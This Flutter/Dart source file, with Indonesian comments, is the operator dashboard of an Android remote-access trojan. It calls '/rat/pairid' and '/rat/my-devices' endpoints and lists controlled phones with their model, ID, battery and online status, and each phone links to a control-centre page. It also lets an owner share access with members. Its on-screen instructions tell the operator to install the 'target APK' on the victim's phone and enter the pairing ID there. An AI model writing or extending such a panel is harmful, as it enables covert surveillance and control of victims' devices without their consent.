import 'package:font_awesome_flutter/font_awesome_flutter.dart';
import 'package:flutter/material.dart';
import 'config.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'dart:convert';
import 'dart:async';
import 'device_permission.dart';
import 'control_panel.dart';
import 'theme_provider.dart';

class DeviceDashboardPage extends StatefulWidget {
  final String username;
  final String role;
  final String sessionKey;
  DeviceDashboardPage({
      super.key, this.username = '', this.role ='', this.sessionKey =''});
  @override State<DeviceDashboardPage> createState() => _DDState();
}

class _DDState extends State<DeviceDashboardPage> {
  ThemeProvider get tp => ThemeProvider();
  // ── Warna Tema Biru Neon ──────────────────────────────────────────────── // Latar belakang sangat gelap kebiruan // Warna permukaan kartu
  static const _border = Color(0xFF1A2744); // Warna border tipis // Biru neon terang (Cyan) // Biru neon standar
  static const _textP   = Color(0xFFE0F7FA); // Teks utama terang kebiruan
  static const _textS   = Color(0xFF546E7A); // Teks sekunder abu-abu biru

  List<dynamic> _visible = [];
  bool   _loading  = true;
  String? _errorMsg;
  String  _pairId  = '';
  bool get _isOwner => widget.role.toLowerCase() == 'owner';
  PermissionResult? _perm;
  Timer? _timer;

  @override
  void initState() {
    super.initState();
    _loadAll();
    _timer = Timer.periodic(const Duration(seconds: 20), (_) => _loadAll());
  }

  @override void dispose() { _timer?.cancel(); super.dispose(); }

  // ── Ambil pairId + device list sekaligus ──────────────────────────────────
  Future<void> _loadAll() async {
    if (!mounted) return;
    try {
      // 1. Ambil pairId akun ini
      final pRes = await http
          .get(Uri.parse('${ApiConfig.baseUrl}/rat/pairid?key=${widget.sessionKey}'))
          .timeout(const Duration(seconds: 8));
      if (pRes.statusCode == 200) {
        final pd = jsonDecode(pRes.body);
        if (pd['valid'] == true && pd['pairId'] != null) {
          if (mounted) setState(() => _pairId = pd['pairId'].toString());
        }
      }

      // 2. Ambil device list (filter by owner / permission)
      final dRes = await http
          .get(Uri.parse('${ApiConfig.baseUrl}/rat/my-devices?key=${widget.sessionKey}'))
          .timeout(Duration(seconds: 10));

      if (!mounted) return;
      if (dRes.statusCode != 200) {
        setState(() { _loading = false; _errorMsg = 'Server error ${dRes.statusCode}'; });
        return;
      }

      final body = jsonDecode(dRes.body);
      if (body['valid'] != true) {
        setState(() { _loading = false; _errorMsg = body['message'] ?? 'Error'; });
        return;
      }

      List<dynamic> devices = List<dynamic>.from(body['devices'] ?? []);

      // Tandai online/offline
      final now = DateTime.now();
      for (var d in devices) {
        try {
          final seen = DateTime.parse(d['lastSeen']?.toString() ?? '');
          d['online'] = now.difference(seen).inSeconds < 30;
        } catch (_) { d['online'] = false; }
      }

      // Kalau member, ambil juga permission
      PermissionResult perm;
      if (_isOwner) {
        perm = PermissionResult(approved: true, allDevices: true, devices: []);
      } else {
        perm = await DevicePermissionStore.getFor(widget.username, widget.sessionKey);
      }

      if (mounted) setState(() {
        _visible = devices; _perm = perm; _loading = false; _errorMsg = null;
      });
    } catch (e) {
      if (mounted) setState(() { _loading = false; _errorMsg = e.toString(); });
    }
  }

  int get _active => _visible.where((d) => d['online'] == true).length;

  // ── Copy pairId ke clipboard ───────────────────────────────────────────────
  void _copyPairId() {
    if (_pairId.isEmpty) return;
    Clipboard.setData(ClipboardData(text: _pairId));
    ScaffoldMessenger.of(context).showSnackBar(SnackBar(
        backgroundColor: Color(0xFF2979FF),
        content: Text('ID berhasil disalin!'),
        duration: Duration(seconds: 2)));
  }

  @override
  Widget build(BuildContext context) {
    final denied = _perm != null && !_perm!.approved && !_isOwner;

    return Scaffold(
      backgroundColor: tp.bg,
      body: SafeArea(child: Column(children: [
        // ─ Header ─────────────────────────────────────────────────────────
        Container(
          padding: EdgeInsets.fromLTRB(18, 14, 18, 10),
          decoration: BoxDecoration(
            color: tp.card,
            border: Border(bottom: BorderSide(color: _border, width: 1)),
            boxShadow: [
              BoxShadow(
                color: tp.accent.withOpacity(0.1),
                blurRadius: 15,
                spreadRadius: 2,
                offset: Offset(0, 4)
              )
            ]
          ),
          child: Column(children: [
            Row(children: [
              _statBox('ONLINE', '$_active', Colors.cyanAccent),
              Spacer(),
              Column(children: [
                Text('DEVICE DASHBOARD',
                    style: TextStyle(
                      color: tp.accent,
                      fontSize: 11,
                      letterSpacing: 2,
                      fontWeight: FontWeight.bold
                    )
                ),
                SizedBox(height: 4),
                Text('@${widget.username}',
                    style: TextStyle(color: _textS, fontSize: 9)),
              ]),
              Spacer(),
              _statBox('TOTAL', '${_visible.length}', tp.accent),
            ]),

            // ── PairID box — hanya tampil kalau ada ───────────────────────
            if (_pairId.isNotEmpty) ...[
              SizedBox(height: 12),
              GestureDetector(
                onTap: _copyPairId,
                child: Container(
                  width: double.infinity,
                  padding: EdgeInsets.symmetric(horizontal: 14, vertical: 12),
                  decoration: BoxDecoration(
                    color: tp.accent.withOpacity(0.05),
                    borderRadius: BorderRadius.circular(12),
                    border: Border.all(color: tp.accent.withOpacity(0.3), width: 1),
                  ),
                  child: Row(children: [
                    Icon(Icons.link_rounded, color: tp.accent, size: 18),
                    SizedBox(width: 12),
                    Expanded(
                      child: Column(
                        crossAxisAlignment: CrossAxisAlignment.start,
                        children: [
                          Text('ID PAIRING (bagikan ke target)',
                              style: TextStyle(
                                color: _textS,
                                fontSize: 9,
                                letterSpacing: 1
                              )
                          ),
                          SizedBox(height: 4),
                          Text(_pairId,
                              style: TextStyle(
                                  color: tp.accent,
                                  fontSize: 16,
                                  fontWeight: FontWeight.bold,
                                  letterSpacing: 3,
                                  fontFamily: 'monospace'
                              )
                          ),
                        ]
                      )
                    ),
                    SizedBox(width: 8),
                    Column(
                      crossAxisAlignment: CrossAxisAlignment.center,
                      children: [
                        Icon(Icons.copy_rounded, color: tp.accent, size: 18),
                        SizedBox(height: 4),
                        Text('SALIN',
                            style: TextStyle(
                              color: tp.accent.withOpacity(0.8),
                              fontSize: 8,
                              fontWeight: FontWeight.bold
                            )
                        ),
                      ],
                    ),
                  ]),
                ),
              ),
              const SizedBox(height: 6),
              Text(
                'Tap untuk menyalin ID • Hanya Owner yang memiliki ID ini',
                style: TextStyle(color: _textS, fontSize: 9),
                textAlign: TextAlign.center
              ),
            ],
          ]),
        ),

        // ─ Error/Denied ──────────────────────────────────────────────────
        if (_errorMsg != null)
          _banner(Icons.error_rounded, _errorMsg!, Colors.cyanAccent),
        if (denied && _errorMsg == null)
          _banner(Icons.lock_rounded, 'Akses belum disetujui Owner. Hubungi Owner untuk mendapat akses.', Colors.cyanAccent),
        if (!_isOwner && !denied && _errorMsg == null && _perm != null && _perm!.approved)
          _banner(Icons.check_circle_rounded, 'Akses diizinkan Owner. Kamu melihat device yang dibagikan.', Colors.cyanAccent),

        // ─ Toolbar ────────────────────────────────────────────────────────
        Padding(
          padding: EdgeInsets.fromLTRB(16, 10, 16, 6),
          child: Row(children: [
            Text('CONNECTED DEVICES',
                style: TextStyle(
                  color: _textS,
                  fontSize: 10,
                  fontWeight: FontWeight.bold,
                  letterSpacing: 1.5
                )
            ),
            Spacer(),
            GestureDetector(
              onTap: () {
                setState(() { _loading = true; _errorMsg = null; });
                _loadAll();
              },
              child: Icon(Icons.refresh_rounded, color: tp.accent, size: 18)
            ),
            SizedBox(width: 12),
            if (_isOwner)
              GestureDetector(
                onTap: () async {
                  await Navigator.push(context, MaterialPageRoute(
                    builder: (_) => DevicePermissionManagerPage(
                      sessionKey: widget.sessionKey,
                      allDevices: _visible
                    )
                  ));
                  _loadAll();
                },
                child: Container(
                  padding: EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                  decoration: BoxDecoration(
                    color: tp.accent.withOpacity(0.1),
                    borderRadius: BorderRadius.circular(8),
                    border: Border.all(color: tp.accent.withOpacity(0.4))
                  ),
                  child: Row(children: [
                    Icon(Icons.manage_accounts_rounded, color: tp.accent, size: 14),
                    SizedBox(width: 6),
                    Text('Kelola Akses',
                        style: TextStyle(color: tp.accent, fontSize: 11)),
                  ])
                )
              ),
            SizedBox(width: 10),
            GestureDetector(
              onTap: () => Navigator.pop(context),
              child: Icon(Icons.close_rounded, color: Colors.redAccent, size: 18)
            ),
          ])
        ),

        // ─ Device Grid ────────────────────────────────────────────────────
        Expanded(
          child: _loading
              ? Center(
                  child: CircularProgressIndicator(
                    color: tp.accent,
                    strokeWidth: 2,
                  )
                )
              : _visible.isEmpty
                  ? Center(
                      child: Column(
                        mainAxisSize: MainAxisSize.min,
                        children: [
                          Icon(Icons.devices_other_rounded,
                              color: _border, size: 52),
                          const SizedBox(height: 14),
                          Text(denied ? 'AKSES DITOLAK' : 'NO DEVICES',
                              style: TextStyle(
                                color: _textP,
                                fontWeight: FontWeight.bold,
                                letterSpacing: 2,
                                fontSize: 13
                              )
                          ),
                          SizedBox(height: 6),
                          Text(denied ? 'Hubungi Owner' : 'Belum ada device terhubung',
                              style: TextStyle(color: _textS, fontSize: 11)),
                          if (!denied) ...[
                            SizedBox(height: 20),
                            Container(
                              margin: EdgeInsets.symmetric(horizontal: 40),
                              padding: EdgeInsets.all(16),
                              decoration: BoxDecoration(
                                color: tp.accent.withOpacity(0.05),
                                borderRadius: BorderRadius.circular(12),
                                border: Border.all(color: tp.accent.withOpacity(0.2))
                              ),
                              child: Column(children: [
                                Icon(Icons.info_outline_rounded,
                                    color: tp.accent, size: 22),
                                const SizedBox(height: 10),
                                const Text('Cara hubungkan device:',
                                    style: TextStyle(
                                      color: _textP,
                                      fontSize: 11,
                                      fontWeight: FontWeight.bold
                                    )
                                ),
                                const SizedBox(height: 8),
                                const Text(
                                  '1. Install APK target di HP korban\n2. Buka APK → masukkan ID Pairing di atas\n3. Device otomatis muncul di sini',
                                  style: TextStyle(color: _textS, fontSize: 10),
                                  textAlign: TextAlign.center,
                                ),
                              ]),
                            ),
                          ],
                        ]
                      )
                    )
                  : GridView.builder(
                      padding: const EdgeInsets.fromLTRB(14, 8, 14, 100),
                      gridDelegate: const SliverGridDelegateWithFixedCrossAxisCount(
                        crossAxisCount: 3,
                        crossAxisSpacing: 10,
                        mainAxisSpacing: 10,
                        childAspectRatio: 0.72
                      ),
                      itemCount: _visible.length,
                      itemBuilder: (ctx, i) {
                        final d = _visible[i];
                        final on = d['online'] == true;
                        final sc = on ? Colors.cyanAccent : Colors.redAccent;

                        return GestureDetector(
                          onTap: () => Navigator.push(ctx, MaterialPageRoute(
                              builder: (_) => ControlCenterPage(
                                  targetDevice: d, role: widget.role))),
                          child: Container(
                            padding: EdgeInsets.all(10),
                            decoration: BoxDecoration(
                              color: tp.card,
                              borderRadius: BorderRadius.circular(14),
                              border: Border.all(
                                color: on
                                  ? tp.accent.withOpacity(0.3)
                                  : _border,
                                width: 1
                              ),
                              boxShadow: on
                                ? [
                                    BoxShadow(
                                      color: tp.accent.withOpacity(0.1),
                                      blurRadius: 8,
                                      spreadRadius: 1
                                    )
                                  ]
                                : null
                            ),
                            child: Column(
                              crossAxisAlignment: CrossAxisAlignment.start,
                              children: [
                                Row(
                                  mainAxisAlignment: MainAxisAlignment.spaceBetween,
                                  children: [
                                    Icon(Icons.phone_android_rounded,
                                        color: _textS, size: 14),
                                    Container(
                                      padding: const EdgeInsets.symmetric(
                                          horizontal: 5, vertical: 2),
                                      decoration: BoxDecoration(
                                        color: sc.withOpacity(0.1),
                                        border: Border.all(
                                            color: sc.withOpacity(0.5)),
                                        borderRadius: BorderRadius.circular(6)
                                      ),
                                      child: Row(children: [
                                        Container(
                                          width: 5,
                                          height: 5,
                                          decoration: BoxDecoration(
                                            color: sc,
                                            shape: BoxShape.circle
                                          )
                                        ),
                                        const SizedBox(width: 4),
                                        Text(on ? 'ON' : 'OFF',
                                            style: TextStyle(
                                              color: sc,
                                              fontSize: 7,
                                              fontWeight: FontWeight.bold
                                            )
                                        ),
                                      ]),
                                    ),
                                  ]
                                ),
                                const Spacer(),
                                Text(d['model'] ?? 'Unknown',
                                    style: const TextStyle(
                                      color: _textP,
                                      fontSize: 10,
                                      fontWeight: FontWeight.bold
                                    ),
                                    maxLines: 1,
                                    overflow: TextOverflow.ellipsis
                                ),
                                const SizedBox(height: 4),
                                Text(d['id'] ?? '-',
                                    style: const TextStyle(
                                      color: _textS,
                                      fontSize: 8
                                    ),
                                    maxLines: 1,
                                    overflow: TextOverflow.ellipsis
                                ),
                                const Spacer(),
                                Row(children: [
                                  const Icon(Icons.battery_charging_full_rounded,
                                      color: _textS, size: 11),
                                  const SizedBox(width: 4),
                                  Text('${d['battery'] ?? '?'}%',
                                      style: const TextStyle(
                                        color: _textP,
                                        fontSize: 9
                                      )
                                  ),
                                ]),
                              ],
                            ),
                          ),
                        );
                      }
                    ),
        ),
      ])),
    );
  }

  Widget _banner(dynamic icon, String msg, Color c) => Container(
    margin: const EdgeInsets.fromLTRB(14, 8, 14, 0),
    padding: const EdgeInsets.all(12),
    decoration: BoxDecoration(
      color: c.withOpacity(0.05),
      borderRadius: BorderRadius.circular(10),
      border: Border.all(color: c.withOpacity(0.2))
    ),
    child: Row(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        _DynamicIcon(icon, color: c, size: 16),
        const SizedBox(width: 10),
        Expanded(
          child: Text(msg,
              style: TextStyle(color: c, fontSize: 11, height: 1.4)),
        ),
      ]
    )
  );

  Widget _statBox(String l, String v, Color c) => Column(children: [
    Text(l,
        style: const TextStyle(
          color: _textS,
          fontSize: 8,
          letterSpacing: 1
        )
    ),
    const SizedBox(height: 4),
    Text(v,
        style: TextStyle(
          color: c,
          fontSize: 20,
          fontWeight: FontWeight.bold,
          shadows: [
            Shadow(
              blurRadius: 8,
              color: c.withOpacity(0.5),
              offset: const Offset(0, 0)
            )
          ]
        )
    ),
  ]);
}

// WEBA2APK_DYNAMIC_ICON_START
class _DynamicIcon extends StatelessWidget {
  final dynamic icon;
  final double? size;
  final Color? color;

  const _DynamicIcon(this.icon, {Key? key, this.size, this.color}) : super(key: key);

  @override
  Widget build(BuildContext context) {
    if (icon == null) return const SizedBox(width: 0, height: 0);
    bool isFontAwesome = false;
    try {
      if (icon.runtimeType.toString().contains('FaIcon') || 
          icon.toString().contains('FaIcon') ||
          icon.toString().contains('font_awesome_flutter') ||
          icon.fontPackage == 'font_awesome_flutter') {
        isFontAwesome = true;
      }
    } catch (_) {}
    return Center(
      widthFactor: 1.0,
      heightFactor: 1.0,
      child: isFontAwesome ? FaIcon(icon, size: size, color: color) : Icon(icon, size: size, color: color),
    );
  }
}
// WEBA2APK_DYNAMIC_ICON_END
